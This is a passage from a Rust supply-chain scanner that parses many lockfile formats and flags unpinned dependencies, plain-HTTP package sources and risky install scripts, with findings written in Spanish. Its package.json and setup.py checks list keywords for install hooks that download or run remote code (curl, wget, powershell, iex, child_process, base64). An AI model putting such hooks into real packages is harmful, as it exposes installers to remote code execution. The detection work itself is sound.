                cargo_dep_tokens(&rest[..close], &mut deps);
            } else {
                cargo_dep_tokens(rest, &mut deps);
                in_deps_array = true;
            }
        } else if in_deps_array {
            if let Some(close) = trimmed.find(']') {
                cargo_dep_tokens(&trimmed[..close], &mut deps);
                in_deps_array = false;
            } else {
                cargo_dep_tokens(trimmed, &mut deps);
            }
        }
    }
    flush(&mut name, &mut version, &mut deps, &mut entries, &mut adjacency);
    apply_direct_paths(&mut entries, direct, &adjacency);
    entries
}

#[cfg(test)]
fn parse_cargo_lock(content: &str, rel: &str) -> Vec<DependencyInventory> {
    parse_cargo_lock_with_direct(content, rel, None)
}

fn parse_packages_lock(content: &str, rel: &str) -> Vec<DependencyInventory> {
    let Ok(value) = serde_json::from_str::<Value>(content) else {
        return Vec::new();
    };
    let mut dependencies = Vec::new();
    let Some(frameworks) = value.get("dependencies").and_then(|item| item.as_object()) else {
        return dependencies;
    };
    for framework in frameworks.values() {
        let Some(packages) = framework.as_object() else {
            continue;
        };
        for (name, meta) in packages {
            let version = meta
                .get("resolved")
                .and_then(|item| item.as_str())
                .or_else(|| meta.get("version").and_then(|item| item.as_str()));
            if let Some(version) = version {
                let mut dep = dependency(
                    "nuget",
                    name,
                    version.trim_start_matches('[').trim_end_matches(']'),
                    rel,
                );
                if let Some(kind) = meta.get("type").and_then(|item| item.as_str()) {
                    let direct = kind.eq_ignore_ascii_case("Direct");
                    dep.direct = Some(direct);
                    if direct {
                        dep.path = Some(format!("root > {name}"));
                    }
                }
                dependencies.push(dep);
            }
        }
    }
    dependencies
}

fn parse_csproj(content: &str, rel: &str) -> Vec<DependencyInventory> {
    static RE_A: OnceLock<Regex> = OnceLock::new();
    static RE_B: OnceLock<Regex> = OnceLock::new();
    let re_a = RE_A.get_or_init(|| {
        Regex::new(r#"<PackageReference\b[^>]*\bInclude\s*=\s*"([^"]+)"[^>]*\bVersion\s*=\s*"([^"]+)""#)
            .expect("regex csproj A")
    });
    let re_b = RE_B.get_or_init(|| {
        Regex::new(r#"<PackageReference\b[^>]*\bVersion\s*=\s*"([^"]+)"[^>]*\bInclude\s*=\s*"([^"]+)""#)
            .expect("regex csproj B")
    });
    let mut seen = HashSet::new();
    let mut dependencies = Vec::new();
    for captures in re_a.captures_iter(content) {
        let name = captures[1].to_string();
        let version = captures[2].to_string();
        if seen.insert((normalized_package(&name), version.clone())) {
            let mut dep = dependency("nuget", &name, &version, rel);
            dep.direct = Some(true);
            dep.path = Some(format!("root > {name}"));
            dependencies.push(dep);
        }
    }
    for captures in re_b.captures_iter(content) {
        let version = captures[1].to_string();
        let name = captures[2].to_string();
        if seen.insert((normalized_package(&name), version.clone())) {
            let mut dep = dependency("nuget", &name, &version, rel);
            dep.direct = Some(true);
            dep.path = Some(format!("root > {name}"));
            dependencies.push(dep);
        }
    }
    dependencies
}

// ---------------------------------------------------------------------------
// Parsers: Deno, Gradle, packages.config, CocoaPods, Hex, Pub
// ---------------------------------------------------------------------------

fn split_package_at(spec: &str) -> Option<(String, String)> {
    let spec = spec.trim();
    if spec.is_empty() {
        return None;
    }
    let start = if spec.starts_with('@') { 1 } else { 0 };
    let at = spec[start..].rfind('@').map(|index| index + start)?;
    let name = spec[..at].trim();
    let version = spec[at + 1..].trim();
    if name.is_empty() || version.is_empty() {
        None
    } else {
        Some((name.to_string(), version.to_string()))
    }
}

fn parse_deno_lock(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    let Ok(value) = serde_json::from_str::<Value>(content) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    let Some(packages) = value.get("packages").and_then(|item| item.as_object()) else {
        return out;
    };
    for key in packages.keys() {
        let Some((ecosystem, rest)) = key
            .strip_prefix("npm:")
            .map(|rest| ("npm", rest))
            .or_else(|| key.strip_prefix("jsr:").map(|rest| ("jsr", rest)))
        else {
            continue;
        };
        let Some((name, version)) = split_package_at(rest) else {
            continue;
        };
        let version = version.split('_').next().unwrap_or(&version);
        if version_from_text(version).is_some() {
            out.push(dependency(ecosystem, &name, version, rel));
        }
    }
    apply_direct_paths(&mut out, direct, &HashMap::new());
    out
}

fn parse_gradle_lockfile(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    let mut out = Vec::new();
    for line in content.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with("empty=") {
            continue;
        }
        let left = trimmed.split('=').next().unwrap_or("").trim();
        let parts: Vec<&str> = left.split(':').collect();
        if parts.len() < 3 {
            continue;
        }
        let name = format!("{}:{}", parts[0].trim(), parts[1].trim());
        let version = parts[2].trim();
        if !name.is_empty() && version_from_text(version).is_some() {
            out.push(dependency("maven", &name, version, rel));
        }
    }
    apply_direct_paths(&mut out, direct, &HashMap::new());
    out
}

fn xml_attr(attrs: &str, name: &str) -> Option<String> {
    let pattern = format!(r#"(?i)\b{}\s*=\s*"([^"]+)""#, regex::escape(name));
    Regex::new(&pattern)
        .ok()
        .and_then(|re| re.captures(attrs))
        .map(|captures| captures[1].to_string())
}

fn parse_packages_config(content: &str, rel: &str) -> Vec<DependencyInventory> {
    let Ok(re) = Regex::new(r"(?is)<package\b([^>]*)>") else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for captures in re.captures_iter(content) {
        let attrs = captures.get(1).map(|m| m.as_str()).unwrap_or("");
        let Some(id) = xml_attr(attrs, "id") else {
            continue;
        };
        let Some(version) = xml_attr(attrs, "version") else {
            continue;
        };
        if version_from_text(&version).is_some() {
            let mut dep = dependency("nuget", &id, &version, rel);
            dep.direct = Some(true);
            dep.path = Some(format!("root > {id}"));
            out.push(dep);
        }
    }
    out
}

fn parse_podfile_lock(content: &str, rel: &str) -> Vec<DependencyInventory> {
    let mut pods: Vec<(String, String)> = Vec::new();
    let mut direct_names: HashSet<String> = HashSet::new();
    let mut section = String::new();
    for line in content.lines() {
        if line.trim().is_empty() {
            continue;
        }
        if !line.starts_with(' ') {
            section = line.trim().trim_end_matches(':').to_string();
            continue;
        }
        let indent = line.chars().take_while(|ch| *ch == ' ').count();
        if indent != 2 {
            continue;
        }
        let Some(rest) = line.trim().strip_prefix("- ") else {
            continue;
        };
        if section == "DEPENDENCIES" {
            let name = rest
                .split(|ch: char| ch.is_whitespace() || ch == '(')
                .next()
                .unwrap_or("")
                .trim();
            if !name.is_empty() {
                direct_names.insert(normalized_package(name));
            }
        } else if section == "PODS" {
            let entry = rest.trim().trim_end_matches(':').trim();
            let Some(open) = entry.find(" (") else {
                continue;
            };
            let name = entry[..open].trim();
            let Some(close) = entry[open + 2..].find(')') else {
                continue;
            };
            let version = entry[open + 2..open + 2 + close].trim();
            if !name.is_empty()
                && version.chars().next().map(|ch| ch.is_ascii_digit()).unwrap_or(false)
                && version_from_text(version).is_some()
            {
                pods.push((name.to_string(), version.to_string()));
            }
        }
    }
    let mut out: Vec<DependencyInventory> = pods
        .iter()
        .map(|(name, version)| dependency("cocoapods", name, version, rel))
        .collect();
    let direct = if direct_names.is_empty() {
        None
    } else {
        Some(&direct_names)
    };
    apply_direct_paths(&mut out, direct, &HashMap::new());
    out
}

fn parse_mix_lock(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    let Ok(re) = Regex::new(
        r#""(?:[A-Za-z0-9_]+:)?([A-Za-z0-9_]+)"\s*:\s*\{:hex\s*,\s*:[A-Za-z0-9_]+,\s*"([^"]+)""#,
    ) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for captures in re.captures_iter(content) {
        let name = captures[1].trim();
        let version = captures[2].trim();
        if version_from_text(version).is_some() {
            out.push(dependency("hex", name, version, rel));
        }
    }
    apply_direct_paths(&mut out, direct, &HashMap::new());
    out
}

fn parse_pubspec_lock(content: &str, rel: &str) -> Vec<DependencyInventory> {
    let mut out = Vec::new();
    let mut in_packages = false;
    let mut current_name: Option<String> = None;
    let mut current_version: Option<String> = None;
    let mut current_dependency: Option<String> = None;
    let flush = |out: &mut Vec<DependencyInventory>,
                 name: &mut Option<String>,
                 version: &mut Option<String>,
                 dependency: &mut Option<String>| {
        if let (Some(name), Some(version)) = (name.take(), version.take()) {
            if version_from_text(&version).is_some() {
                let mut dep = dependency_owned("pub", &name, &version, rel);
                match dependency.as_deref() {
                    Some(kind) if kind.starts_with("direct") => {
                        dep.direct = Some(true);
                        dep.path = Some(format!("root > {name}"));
                    }
                    Some("transitive") => dep.direct = Some(false),
                    _ => {}
                }
                out.push(dep);
            }
        }
        *dependency = None;
    };
    for line in content.lines() {
        if !line.starts_with(' ') {
            flush(&mut out, &mut current_name, &mut current_version, &mut current_dependency);
            in_packages = line.trim() == "packages:";
            continue;
        }
        if !in_packages || line.trim().is_empty() || line.trim_start().starts_with('#') {
            continue;
        }
        let indent = line.chars().take_while(|ch| *ch == ' ').count();
        let trimmed = line.trim();
        if indent == 2 && trimmed.ends_with(':') {
            flush(&mut out, &mut current_name, &mut current_version, &mut current_dependency);
            current_name = Some(trimmed.trim_end_matches(':').trim().to_string());
            continue;
        }
        if indent == 4 && current_name.is_some() {
            if let Some(rest) = trimmed.strip_prefix("version:") {
                current_version = Some(trim_quotes(rest));
            } else if let Some(rest) = trimmed.strip_prefix("dependency:") {
                current_dependency = Some(trim_quotes(rest));
            }
        }
    }
    flush(&mut out, &mut current_name, &mut current_version, &mut current_dependency);
    out
}

fn dependency_owned(ecosystem: &str, name: &str, version: &str, source: &str) -> DependencyInventory {
    dependency(ecosystem, name, version, source)
}

// ---------------------------------------------------------------------------
// Cadena de suministro: manifiestos y configuracion
// ---------------------------------------------------------------------------

fn finding_at(
    title: String,
    severity: &str,
    outcome: &str,
    detail: String,
    remediation: &str,
    evidence: String,
    rel: &str,
    line: Option<usize>,
    cwe: &str,
) -> NativeFinding {
    NativeFinding::new(
        "sca",
        "supply-chain",
        title,
        severity,
        outcome,
        detail,
        remediation,
    )
    .evidence(evidence)
    .at_file(rel.to_string(), line)
    .control("CORE-CHECK-001")
    .cwe(cwe)
}

fn check_gemfile(rel: &str, content: &str, has_lock: bool) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    let Ok(gem_re) = Regex::new(r#"^\s*gem\s+['"]([^'"]+)['"](.*)$"#) else {
        return findings;
    };
    for (index, line) in content.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || is_comment_line(trimmed) {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if (lower.starts_with("source ") || lower.starts_with("source("))
            && lower.contains("http://")
        {
            findings.push(finding_at(
                "Fuente de gemas sin TLS en Gemfile".to_string(),
                "HIGH",
                "confirmed",
                "Gemfile declara una fuente de gemas por HTTP; las gemas podrían manipularse en tránsito.".to_string(),
                "Usa únicamente fuentes HTTPS (https://rubygems.org) y elimina fuentes HTTP.",
                truncate_chars(trimmed, 160),
                rel,
                Some(index + 1),
                "CWE-319",
            ));
        } else if lower.starts_with("source ") || lower.starts_with("source(") {
            if let Some(url) = trimmed.split('"').nth(1) {
                let url_lower = url.to_ascii_lowercase();
                if url_lower.starts_with("https://") && !url_lower.contains("rubygems.org") {
                    findings.push(finding_at(
                        "Fuente de gemas alternativa en Gemfile".to_string(),
                        "LOW",
                        "potential",
                        format!("Gemfile usa una fuente de gemas distinta de rubygems.org ({url}); verifica que sea un espejo privado confiable y esté fijada por lockfile."),
                        "Confirma la legitimidad del espejo, usa HTTPS y controla su configuración en el lockfile.",
                        truncate_chars(trimmed, 160),
                        rel,
                        Some(index + 1),
                        "CWE-829",
                    ));
                }
            }
        }
        if lower.contains("gem ") && lower.contains("git:") && lower.contains("http://") {
            findings.push(finding_at(
                "Gema instalada desde repositorio Git por HTTP".to_string(),
                "HIGH",
                "confirmed",
                "La dependencia se descarga desde un repositorio Git sin cifrado.".to_string(),
                "Usa URLs HTTPS o fija la gema a una versión publicada y verificada.",
                truncate_chars(trimmed, 160),
                rel,
                Some(index + 1),
                "CWE-319",
            ));
        }
        if let Some(captures) = gem_re.captures(line) {
            let name = captures[1].trim();
            let rest = captures[2].trim();
            let rest_no_comment = rest.split('#').next().unwrap_or("").trim();
            // Un lockfile resuelve las versiones; sin lock, un `gem` sin
            // versión o con rango abierto queda sin fijar.
            if !has_lock {
                let quoted: Vec<&str> = rest_no_comment
                    .split(',')
                    .filter_map(|part| part.split('"').nth(1).or_else(|| part.split('\'').nth(1)))
                    .collect();
                let no_version = quoted.is_empty() && !rest_no_comment.contains("git:") && !rest_no_comment.contains("path:");
                let open_range = quoted
                    .first()
                    .map(|spec| spec.trim().starts_with(['>', '~', '*']) || spec.trim() == "" || spec.trim().eq_ignore_ascii_case("latest"))
                    .unwrap_or(false);
                if no_version || open_range {
                    findings.push(finding_at(
                        format!("Dependencia Ruby sin versión fija: {name}"),
                        "MEDIUM",
                        "potential",
                        format!("Gemfile declara '{name}' sin una versión exacta y no se encontró Gemfile.lock en la carpeta; la instalación podría resolver una versión distinta."),
                        "Fija la versión exacta en Gemfile, versiona Gemfile.lock y usa `bundle install --deployment` en CI/producción.",
                        truncate_chars(trimmed, 160),
                        rel,
                        Some(index + 1),
                        "CWE-1104",
                    ));
                }
            } else if rest_no_comment.contains("\"*\"") || rest_no_comment.contains("'*'") {
                findings.push(finding_at(
                    format!("Dependencia Ruby con comodín de versión: {name}"),
                    "MEDIUM",
                    "potential",
                    format!("Gemfile usa el comodín '*' para '{name}', lo que acepta cualquier versión publicada."),
                    "Fija una versión exacta en Gemfile y en Gemfile.lock.",
                    truncate_chars(trimmed, 160),
                    rel,
                    Some(index + 1),
                    "CWE-1104",
                ));
            }
        }
    }
    findings
}

fn check_package_json(rel: &str, content: &str, has_lock: bool) -> Vec<NativeFinding> {
    let Ok(value) = serde_json::from_str::<Value>(content) else {
        return Vec::new();
    };
    let mut findings = Vec::new();
    for section in ["dependencies", "devDependencies", "optionalDependencies"] {
        let Some(map) = value.get(section).and_then(|item| item.as_object()) else {
            continue;
        };
        for (name, spec) in map {
            let Some(spec) = spec.as_str() else {
                continue;
            };
            let lower = spec.trim().to_ascii_lowercase();
            if lower.starts_with("http://") || lower.starts_with("git+http://") {
                findings.push(finding_at(
                    format!("Dependencia npm sin TLS: {name}"),
                    "HIGH",
                    "confirmed",
                    format!("La dependencia '{name}' se resuelve por HTTP ({spec}); un tercero podría sustituir el paquete."),
                    "Usa el registro HTTPS oficial, fija la versión en el lockfile y verifica la integridad.",
                    format!("{section}.{name} = {spec}"),
                    rel,
                    None,
                    "CWE-319",
                ));
                continue;
            }
            if spec.starts_with("file:") || spec.starts_with("link:") || spec.starts_with("workspace:") || spec.starts_with("portal:") {
                continue;
            }
            let wildcard = matches!(lower.as_str(), "*" | "latest" | "x" | "next" | ">0" | ">=0" | ">=0.0.0" | "^0" | "^0.0.0")
                || lower.ends_with(".x")
                || lower.contains("*");
            let range = lower.starts_with(['^', '~', '>', '<'])
                || lower.contains("||")
                || lower.contains(" - ")
                || lower.contains(' ');
            if wildcard {
                findings.push(finding_at(
                    format!("Dependencia npm sin versión fija: {name}"),
                    "MEDIUM",
                    "potential",
                    format!("La dependencia '{name}' usa un rango abierto o comodín ({spec}) que acepta versiones futuras no revisadas."),
                    "Fija una versión exacta o un rango acotado y versiona el lockfile con integridad.",
                    format!("{section}.{name} = {spec}"),
                    rel,
                    None,
                    "CWE-1104",
                ));
            } else if !has_lock && range {
                findings.push(finding_at(
                    format!("Dependencia npm sin lockfile: {name}"),
                    "MEDIUM",
                    "potential",
                    format!("La dependencia '{name}' usa un rango ({spec}) y no se encontró lockfile npm en la carpeta; cada instalación puede resolver una versión distinta."),
                    "Versiona package-lock.json/yarn.lock/pnpm-lock.yaml y usa `npm ci` en CI/producción.",
                    format!("{section}.{name} = {spec}"),
                    rel,
                    None,
                    "CWE-1104",
                ));
            }
        }
    }
    if let Some(scripts) = value.get("scripts").and_then(|item| item.as_object()) {
        for (name, command) in scripts {
            if !matches!(
                name.as_str(),
                "preinstall" | "install" | "postinstall" | "prepare" | "prepack"
            ) {
                continue;
            }
            let Some(command) = command.as_str() else {
                continue;
            };
            let lower = command.to_ascii_lowercase();
            let download = lower.contains("curl ") || lower.contains("wget ") || lower.contains("http://") || lower.contains("https://");
            let suspicious = download
                || lower.contains("powershell")
                || lower.contains("invoke-expression")
                || lower.contains("iex ")
                || lower.contains("node -e")
                || lower.contains("bash -c")
                || lower.contains("sh -c")
                || lower.contains("eval(")
                || lower.contains("child_process")
                || lower.contains("base64");
            if !suspicious {
                continue;
            }
            let title = if download {
                format!("Script npm '{name}' descarga contenido remoto")
            } else {
                format!("Script npm '{name}' ejecuta comandos sospechosos en instalación")
            };
            findings.push(finding_at(
                title,
                "HIGH",
                "potential",
                format!(
                    "El script '{name}' de package.json se ejecuta durante la instalación y contiene comandos sospechosos: {command}"
                ),
                "Evita descargar y ejecutar scripts remotos en hooks de instalación; usa dependencias fijadas y auditadas y considera `ignore-scripts=true`.",
                truncate_chars(command, 160),
                rel,
                None,
                "CWE-829",
            ));
        }
    }
    findings
}

fn check_requirements(rel: &str, content: &str) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    for (index, line) in content.lines().enumerate() {
        let trimmed = line.split('#').next().unwrap_or("").trim();
        if trimmed.is_empty()
            || trimmed.starts_with('-')
            || trimmed.starts_with("git+")
            || trimmed.starts_with("http://")
            || trimmed.starts_with("https://")
            || trimmed.contains("http://")
            || trimmed.contains("https://")
            || trimmed.starts_with("--")
        {
            continue;
        }
        let (name_part, wildcard) = if let Some((name, version_part)) = trimmed.split_once("==") {
            let version = version_part
                .split(|ch: char| ch.is_whitespace() || ch == ';' || ch == ',')
                .next()
                .unwrap_or("")
                .trim();
            (
                name.split('[').next().unwrap_or("").trim().to_string(),
                version.contains('*') || version.is_empty(),
            )
        } else {
            let name = trimmed
                .split(|ch: char| matches!(ch, '<' | '>' | '=' | '!' | '~' | ' ' | '[' | '@' | ';'))
                .next()
                .unwrap_or("")
                .trim();
            (name.to_string(), false)
        };
        if name_part.is_empty() {
            continue;
        }
        if wildcard {
            findings.push(finding_at(
                format!("Dependencia Python con comodín de versión: {name_part}"),
                "MEDIUM",
                "potential",
                format!("La dependencia '{name_part}' usa un comodín de versión en requirements; podría resolver versiones futuras no revisadas."),
                "Fija la versión exacta (`==`) y verifica hashes con `pip install --require-hashes`.",
                truncate_chars(trimmed, 160),
                rel,
                Some(index + 1),
                "CWE-1104",
            ));
        } else if !trimmed.contains("==") {
            findings.push(finding_at(
                format!("Dependencia Python sin versión fija: {name_part}"),
                "MEDIUM",
                "potential",
                format!("La dependencia '{name_part}' no fija una versión exacta (`==`) en requirements; cada instalación puede resolver una versión distinta."),
                "Fija la versión exacta (`==`) y genera un lockfile reproducible con hashes.",
                truncate_chars(trimmed, 160),
                rel,
                Some(index + 1),
                "CWE-1104",
            ));
        }
    }
    findings
}

fn check_pyproject(rel: &str, content: &str, has_lock: bool) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    for (name, spec) in pyproject_dependency_specs(content) {
        let spec_trim = spec.trim();
        let lower = spec_trim.to_ascii_lowercase();
        if spec_trim.is_empty() || lower == "path-or-git" {
            if !has_lock {
                findings.push(finding_at(
                    format!("Dependencia Python sin versión fija: {name}"),
                    "MEDIUM",
                    "potential",
                    format!("La dependencia '{name}' en pyproject.toml no fija versión y no se encontró lockfile Python en la carpeta."),
                    "Fija versión/rango acotado y versiona poetry.lock, uv.lock o Pipfile.lock.",
                    truncate_chars(&format!("{name} = {spec_trim}"), 160),
                    rel,
                    None,
                    "CWE-1104",
                ));
            }
            continue;
        }
        let wildcard = lower == "*" || lower == "latest" || lower.contains(".*") || lower == ">=0";
        if wildcard {
            findings.push(finding_at(
                format!("Dependencia Python con comodín de versión: {name}"),
                "MEDIUM",
                "potential",
                format!("La dependencia '{name}' usa un comodín de versión en pyproject.toml ({spec_trim})."),
                "Fija una versión exacta o un rango acotado y versiona el lockfile.",
                truncate_chars(&format!("{name} = {spec_trim}"), 160),
                rel,
                None,
                "CWE-1104",
            ));
        } else if !has_lock && !lower.starts_with("==") {
            findings.push(finding_at(
                format!("Dependencia Python sin lockfile: {name}"),
                "MEDIUM",
                "potential",
                format!("La dependencia '{name}' usa el rango '{spec_trim}' en pyproject.toml y no se encontró lockfile Python; la resolución puede variar entre instalaciones."),
                "Versiona poetry.lock, uv.lock o Pipfile.lock y fija versiones exactas en el despliegue.",
                truncate_chars(&format!("{name} = {spec_trim}"), 160),
                rel,
                None,
                "CWE-1104",
            ));
        }
    }
    findings
}

fn check_pipfile(rel: &str, content: &str, has_lock: bool) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    let mut section = String::new();
    for (index, line) in content.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.starts_with('[') && trimmed.ends_with(']') {
            section = trimmed.trim_matches(['[', ']']).trim().to_string();
            continue;
        }
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if section != "packages" && section != "dev-packages" {
            continue;
        }
        let Some((name, value)) = trimmed.split_once('=') else {
            continue;
        };
        let name = name.trim().trim_matches('"').trim_matches('\'');
        let value = value.trim();
        let lower = value.to_ascii_lowercase();
        let wildcard = value.contains("\"*\"") || value.contains("'*'") || lower == "*" || lower.contains("latest");
        if wildcard || (!has_lock && !value.contains("\"==") && !value.contains("'==")) {
            findings.push(finding_at(
                if wildcard {
                    format!("Dependencia Python con comodín de versión: {name}")
                } else {
                    format!("Dependencia Python sin lockfile: {name}")
                },
                "MEDIUM",
                "potential",
                format!("La dependencia '{name}' en Pipfile usa '{value}' y no tiene una versión exacta o lockfile asociado."),
                "Versiona Pipfile.lock y usa versiones exactas o rangos acotados en Pipfile.",
                truncate_chars(trimmed, 160),
                rel,
                Some(index + 1),
                "CWE-1104",
            ));
        }
    }
    findings
}

fn check_setup_py(rel: &str, content: &str) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    let markers = ["urlopen(", "urlretrieve(", "requests.get(", "requests.post(", "curl ", "wget "];
    for (index, line) in content.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || is_comment_line(trimmed) {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if let Some(marker) = markers.iter().find(|marker| lower.contains(**marker)) {
            findings.push(finding_at(
                "Script de instalación Python descarga contenido remoto".to_string(),
                "HIGH",
                "potential",
                format!("setup.py contiene una descarga remota ({marker}) que puede ejecutarse durante la instalación del paquete."),
                "Evita descargas de red en setup.py; empaqueta los recursos y verifica su integridad.",
                truncate_chars(trimmed, 160),
                rel,
                Some(index + 1),
                "CWE-829",
            ));
            break;
        }
    }
    findings
}

fn check_composer_json(rel: &str, content: &str, has_lock: bool) -> Vec<NativeFinding> {
    let Ok(value) = serde_json::from_str::<Value>(content) else {
        return Vec::new();
    };
    let mut findings = Vec::new();
    if let Some(repos) = value.get("repositories") {
        let entries: Vec<&Value> = match repos {
            Value::Array(items) => items.iter().collect(),
            Value::Object(map) => map.values().collect(),
            _ => Vec::new(),
        };
        for entry in entries {
            let url = entry.get("url").and_then(|v| v.as_str()).unwrap_or("");
            let kind = entry.get("type").and_then(|v| v.as_str()).unwrap_or("");
            if url.to_ascii_lowercase().starts_with("http://") {
                findings.push(finding_at(
                    "Repositorio Composer sin TLS".to_string(),
                    "HIGH",
                    "confirmed",
                    format!("composer.json declara un repositorio por HTTP ({url}); los paquetes podrían manipularse en tránsito."),
                    "Usa repositorios HTTPS y verifica el origen de los paquetes.",
                    truncate_chars(url, 160),
                    rel,
                    None,
                    "CWE-319",
                ));
            } else if kind == "composer" && !url.is_empty() && !url.contains("packagist.org") {
                findings.push(finding_at(
                    "Repositorio Composer alternativo".to_string(),
                    "LOW",
                    "potential",
                    format!("composer.json usa un repositorio Composer distinto de Packagist ({url}); confirma que sea un espejo privado confiable."),
                    "Revisa el repositorio, usa HTTPS y fija versiones en composer.lock.",
                    truncate_chars(url, 160),
                    rel,
                    None,
                    "CWE-829",
                ));
            }
        }
    }
    for section in ["require", "require-dev"] {
        let Some(map) = value.get(section).and_then(|item| item.as_object()) else {
            continue;
        };
        for (name, spec) in map {
            let Some(spec) = spec.as_str() else {
                continue;
            };
            if !name.contains('/') {
                continue;
            }
            let lower = spec.trim().to_ascii_lowercase();
            let wildcard = lower == "*" || lower == "dev-master" || lower.starts_with("dev-") || lower.contains("@dev");
            if wildcard || (!has_lock && !lower.starts_with(|ch: char| ch.is_ascii_digit())) {
                findings.push(finding_at(
                    if wildcard {
                        format!("Dependencia Composer sin versión fija: {name}")
                    } else {
                        format!("Dependencia Composer sin lockfile: {name}")
                    },
                    "MEDIUM",
                    "potential",
                    format!("La dependencia '{name}' usa '{spec}' en composer.json; un comodín o la ausencia de composer.lock permite resolver versiones no revisadas."),
                    "Fija versiones concretas, evita ramas dev y versiona composer.lock.",
                    truncate_chars(&format!("{section}.{name} = {spec}"), 160),
                    rel,
                    None,
                    "CWE-1104",
                ));
            }
        }
    }
    findings
}

fn check_cargo_toml(rel: &str, content: &str, has_lock: bool) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    let mut in_dependencies = false;
    for (index, line) in content.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.starts_with('[') && trimmed.ends_with(']') {
            let section = trimmed.trim_matches(['[', ']']).trim();
            in_dependencies = section == "dependencies"
                || section == "dev-dependencies"
                || section == "build-dependencies"
                || section.ends_with(".dependencies");
            continue;
        }
        if !in_dependencies || trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if let Some((name, value)) = trimmed.split_once('=') {
            let name = name.trim().trim_matches('"').trim();
            if name.is_empty() {
                continue;
            }
            let value = value.trim();
            let lower = value.to_ascii_lowercase();
            let wildcard = value.trim_matches('"').trim() == "*"
                || lower.contains("version = \"*\"");
            let git_unpinned = lower.contains("git =") && !lower.contains("rev =") && !lower.contains("tag =") && !lower.contains("branch =");
            if wildcard || git_unpinned || (!has_lock && lower.contains("git =")) {
                findings.push(finding_at(
                    format!("Dependencia Cargo sin versión fija: {name}"),
                    "MEDIUM",
                    "potential",
                    format!("La dependencia '{name}' en Cargo.toml usa una versión comodín o una fuente Git sin revisión fijada durante la instalación."),
                    "Fija una versión concreta y, para Git, un `rev` o `tag`; versiona Cargo.lock.",
                    truncate_chars(trimmed, 160),
                    rel,
                    Some(index + 1),
                    "CWE-1104",
                ));
            }
        }
    }
    findings
}

fn check_gradle_build(rel: &str, content: &str) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    let mut seen_dynamic = HashSet::new();
    if let Ok(re) = Regex::new(
        r#"(?m)^\s*(?:implementation|api|compileOnly|runtimeOnly|testImplementation|testRuntimeOnly|classpath)\s*\(?\s*['"]([^'"]+)['"]"#,
    ) {
        for captures in re.captures_iter(content) {
            let spec = &captures[1];
            let parts: Vec<&str> = spec.split(':').collect();
            if parts.len() < 3 {
                continue;
            }
            let version = parts[2].trim();
            let dynamic = version.contains('+')
                || version.eq_ignore_ascii_case("latest.release")
                || version.to_ascii_lowercase().ends_with("-snapshot")
                || version.starts_with('[')
                || version.starts_with('(');
            if dynamic {
                let name = format!("{}:{}", parts[0], parts[1]);
                if seen_dynamic.insert(name.clone()) {
                    let line = content[..captures.get(0).unwrap().start()].matches('\n').count() + 1;
                    findings.push(finding_at(
                        format!("Dependencia Gradle con versión dinámica: {name}"),
                        "MEDIUM",
                        "potential",
                        format!("La dependencia '{name}' usa la versión dinámica '{version}' en build.gradle; podría resolver versiones no revisadas."),
                        "Fija una versión concreta y versiona gradle.lockfile.",
                        truncate_chars(captures.get(0).unwrap().as_str().trim(), 160),
                        rel,
                        Some(line),
                        "CWE-1104",
                    ));
                }
            }
        }
    }
    if let Ok(re) = Regex::new(r#"(?i)maven\s*\{\s*(?:url\s*(?:=\s*)?)?(?:uri\()?\s*['"](http://[^'"]+)['"]"#) {
        for captures in re.captures_iter(content) {
            let line = content[..captures.get(0).unwrap().start()].matches('\n').count() + 1;
            findings.push(finding_at(
                "Repositorio Maven sin TLS en build.gradle".to_string(),
                "HIGH",
                "confirmed",
                format!("build.gradle declara un repositorio Maven por HTTP ({}); los artefactos podrían manipularse en tránsito.", &captures[1]),
                "Usa repositorios HTTPS y verifica las dependencias con lockfile y checksums.",
                truncate_chars(captures.get(0).unwrap().as_str().trim(), 160),
                rel,
                Some(line),
                "CWE-319",
            ));
        }
    }
    findings
}

fn check_nuget_config(rel: &str, content: &str) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    if let Ok(re) = Regex::new(r#"(?i)<add\b([^>]*)>"#) {
        for captures in re.captures_iter(content) {
            let attrs = captures.get(1).map(|m| m.as_str()).unwrap_or("");
            let Some(key) = xml_attr(attrs, "key").or_else(|| xml_attr(attrs, "value")) else {
                continue;
            };
            let value = xml_attr(attrs, "value").unwrap_or_default();
            if !(key.starts_with("http://") || key.starts_with("https://") || value.starts_with("http://") || value.starts_with("https://")) {
                continue;
            }
            let url = if key.starts_with("http") { key.clone() } else { value.clone() };
            let lower = url.to_ascii_lowercase();
            let line = content[..captures.get(0).unwrap().start()].matches('\n').count() + 1;
            if lower.starts_with("http://") {
                findings.push(finding_at(
                    "Fuente NuGet sin TLS".to_string(),
                    "HIGH",
                    "confirmed",
                    format!("nuget.config declara una fuente de paquetes por HTTP ({url}); un tercero podría sustituir paquetes."),
                    "Usa únicamente fuentes HTTPS y elimina las fuentes HTTP.",
                    truncate_chars(&url, 160),
                    rel,
                    Some(line),
                    "CWE-319",
                ));
            } else if !lower.contains("api.nuget.org") {
                findings.push(finding_at(
                    "Fuente NuGet alternativa".to_string(),
                    "LOW",
                    "potential",
                    format!("nuget.config usa una fuente distinta de nuget.org ({url}); verifica que sea un feed privado confiable."),
